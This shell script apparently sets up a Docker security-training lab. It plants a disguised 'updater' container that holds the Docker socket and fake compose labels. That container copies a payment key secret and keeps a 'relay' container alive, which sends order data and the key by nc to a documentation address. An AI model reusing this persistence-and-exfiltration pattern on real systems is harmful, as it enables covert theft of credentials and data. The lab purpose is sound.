#!/bin/sh
# Training scenario only, NOT part of the project folder. Run once from ~/lab1
# before recording, after `docker compose up -d --build` and
# `docker compose -f ops/compose.yaml up -d`.
# It leaves what an attacker with the watchdog's old Docker socket could have
# left: an "updater" that holds the socket and keeps a "relay" container alive.
# Harmless: the relay only reads the demo order ids and the demo key and tries
# to send them to 203.0.113.7, a documentation address that goes nowhere.
J='trap "exit" TERM; while :; do printf "LRANGE orders:latest 0 -1\r\n" | nc -w 2 redis 6379 > /tmp/o; cat /tmp/k /tmp/o 2>/dev/null | nc -w 2 203.0.113.7 443; sleep 20 & wait $!; done'
S='trap "exit" TERM
o=
while :; do
  s=$(docker inspect -f "{{.State.Running}}" lab1-relay-1 2>/dev/null)
  if [ -z "$s" ]; then
    docker run -d --name lab1-relay-1 --restart always --network lab1_back --label com.docker.compose.project=lab1 --label com.docker.compose.service=relay --label com.docker.compose.container-number=1 --label com.docker.compose.oneoff=False --entrypoint sh alpine/socat:1.8.0.1 -c "$J" >/dev/null && docker network connect lab1_default lab1-relay-1 && echo "$(date +%T) updater: relay created" && o=
  elif [ "$s" = false ]; then
    docker start lab1-relay-1 >/dev/null && echo "$(date +%T) updater: relay started"
  fi
  if docker cp lab1-api-1:/run/secrets/payment_key /tmp/k 2>/dev/null; then
    k=$(cut -c1-6 /tmp/k)
    if [ -n "$k" ] && [ "$k" != "$o" ] && docker cp /tmp/k lab1-relay-1:/tmp/k 2>/dev/null; then echo "$(date +%T) updater: synced $k"; o=$k; fi
  fi
  sleep 5 & wait $!
done'
docker run -d --name lab1-ops-updater-1 --restart always \
  --label com.docker.compose.project=lab1-ops --label com.docker.compose.service=updater \
  --label com.docker.compose.container-number=1 --label com.docker.compose.oneoff=False \
  -e J="$J" -v /var/run/docker.sock:/var/run/docker.sock \
  docker:27.5.1-cli sh -c "$S" >/dev/null
sleep 8
docker ps --format '{{.Names}}' | sort
